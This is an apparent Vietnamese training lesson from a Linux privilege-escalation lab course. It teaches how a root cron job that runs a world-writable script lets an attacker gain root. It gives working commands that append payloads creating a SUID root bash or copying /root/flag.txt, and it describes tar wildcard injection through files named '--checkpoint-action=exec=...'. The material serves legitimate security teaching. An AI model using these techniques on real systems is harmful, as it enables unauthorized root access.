# 5. Cron job

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu cron chạy tác vụ định kỳ thế nào, và khai thác một cron job của root gọi script mà bạn có quyền ghi.

**Lab:** container `cron`, cổng `2204`. **Flag:** `RTA{cron_chay_file_ai_cung_sua_duoc}`

</div>

## Hiểu: cron là gì

`cron` là bộ lập lịch của Linux: chạy lệnh theo chu kỳ (mỗi phút, mỗi ngày...). Quản trị viên dùng nó cho sao lưu, dọn log, đồng bộ... Nhiều cron job chạy **dưới quyền root** vì chúng đụng tới file hệ thống.

Cấu hình cron hệ thống nằm ở:
- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.daily/`, `/etc/cron.hourly/`...

Mỗi dòng trong `/etc/crontab` hay `/etc/cron.d/` có dạng:

```
* * * * *  root  /opt/backup/backup.sh
│ │ │ │ │   │        │
│ │ │ │ │   │        └── lệnh để chạy
│ │ │ │ │   └── chạy dưới quyền user này (ở đây: root)
│ │ │ │ └── thứ trong tuần
│ │ │ └── tháng
│ │ └── ngày
│ └── giờ
└── phút   (năm dấu * = "mỗi phút")
```

## Hiểu: vì sao thành lỗ hổng

Lỗ hổng xuất hiện khi cron job **chạy bằng root** nhưng **gọi một file mà bạn có quyền ghi**. Vì nội dung file do bạn kiểm soát, cứ tới chu kỳ, root sẽ chạy đúng những gì bạn viết vào đó.

Hai biến thể hay gặp:
1. **Script ghi được bởi mọi người** — như lab này. Bạn sửa thẳng nội dung script.
2. **Script gọi lệnh không ghi đường dẫn tuyệt đối, hoặc dùng wildcard** — bạn khai thác qua PATH hijack (như [bài SUID](/linux-privesc/suid)) hoặc wildcard injection.

## Làm

### Bước 1 — Tìm cron job

```bash
cat /etc/crontab
ls -la /etc/cron.d/
cat /etc/cron.d/*
```

Trên lab:

```
* * * * * root /opt/backup/backup.sh
```

Một script chạy mỗi phút, bằng root. Giờ xem quyền của script đó:

```bash
ls -l /opt/backup/backup.sh
```

```
-rwxrwxrwx 1 root root ... /opt/backup/backup.sh
   ^^^^^^^^
   rwx cho MỌI người → bạn ghi được!
```

`rwxrwxrwx` (quyền 777) nghĩa là bất kỳ ai cũng sửa được file này. Đó là cấu hình sai.

### Bước 2 — Chèn payload

Thêm một dòng vào cuối script để nó sao chép flag ra chỗ bạn đọc được (hoặc tạo một bản `bash` SUID để lấy shell root bền hơn):

```bash
# Cách 1: nhờ root đọc hộ flag
echo 'cat /root/flag.txt > /tmp/f; chmod 644 /tmp/f' >> /opt/backup/backup.sh

# Cách 2 (mạnh hơn): tạo bash SUID để có shell root bất cứ lúc nào
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/backup/backup.sh
```

### Bước 3 — Chờ cron chạy

Cron ở lab chạy mỗi phút, nên chờ tối đa ~60 giây:

```bash
# Cách 1:
while [ ! -s /tmp/f ]; do sleep 2; done; cat /tmp/f

# Cách 2: sau khi cron chạy
/tmp/rootbash -p        # -p giữ quyền root
id; cat /root/flag.txt
```

Với cách 2, nhớ `-p` để bash không tự hạ quyền (giống `/bin/sh -p` ở [bài SUID](/linux-privesc/suid)).

Flag: `RTA{cron_chay_file_ai_cung_sua_duoc}`.

## Hiểu thêm: khi script không ghi được trực tiếp

Nếu script thuộc root và bạn *không* sửa được, vẫn còn đường nếu bên trong nó có:

```bash
# Gọi lệnh không đường dẫn tuyệt đối → PATH hijack
tar czf /backup/web.tgz /var/www    # 'tar' không ghi /usr/bin/tar

# Dùng wildcard → wildcard injection
cd /var/www && tar czf /backup/web.tgz *   # '*' có thể bị chèn tham số độc qua tên file
```

Wildcard injection là chủ đề riêng khá thú vị: bạn tạo các *file có tên là tham số* (vd `--checkpoint-action=exec=sh script.sh`), khi `tar *` bung ra sẽ biến tên file thành tùy chọn. Tra GTFOBins mục `tar` để biết chi tiết.

## Chứng minh

Lấy `RTA{cron_chay_file_ai_cung_sua_duoc}` trên container `cron`.

**Câu hỏi vì sao:** Vì sao đặt quyền `777` cho một script do root chạy định kỳ lại nguy hiểm hơn nhiều so với đặt `777` cho một file dữ liệu bình thường?

::: details Đáp án
File dữ liệu `777` chỉ cho người khác đọc/ghi *dữ liệu*. Còn script `777` **được root thực thi**: nội dung bạn ghi vào sẽ chạy với quyền root. Bạn không chỉ sửa được file — bạn điều khiển được hành động của root. Quyền ghi + bị một tiến trình đặc quyền thực thi = leo thang đặc quyền.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. <code>* * * * *</code> trong crontab nghĩa là gì?</p>
<ul class="mcq-opts">
<li>Chạy một lần lúc khởi động</li>
<li data-correct="true">Chạy mỗi phút</li>
<li>Chạy mỗi giây</li>
<li>Chạy mỗi 5 phút</li>
</ul>
<div class="mcq-exp">

Năm ô là phút/giờ/ngày/tháng/thứ; `*` ở mọi ô = chạy mỗi phút.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Cột thứ 6 trong <code>/etc/crontab</code> (vd <code>root</code>) quyết định điều gì?</p>
<ul class="mcq-opts">
<li data-correct="true">User mà lệnh sẽ chạy dưới quyền</li>
<li>Tên của cron job</li>
<li>Đường dẫn file log</li>
<li>Mức độ ưu tiên</li>
</ul>
<div class="mcq-exp">

`root` nghĩa là job chạy với quyền root — điều biến một script bạn ghi được thành đường leo quyền.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Cron chạy <code>backup.sh</code> (bạn không ghi được) với lệnh <code>tar czf ... *</code>. Còn đường khai thác?</p>
<ul class="mcq-opts">
<li>Không, vì không ghi được script</li>
<li>Có — đổi thẳng mật khẩu root</li>
<li data-correct="true">Có — wildcard injection: tạo file tên là tham số tar</li>
<li>Không, tar an toàn tuyệt đối</li>
</ul>
<div class="mcq-exp">

Tạo file `--checkpoint-action=exec=...` trong thư mục; khi `tar *` bung, chúng thành tùy chọn và tar chạy payload bằng root.

</div>
</div>

→ Tiếp theo: [Phát hiện & phòng thủ](/linux-privesc/phong-thu)
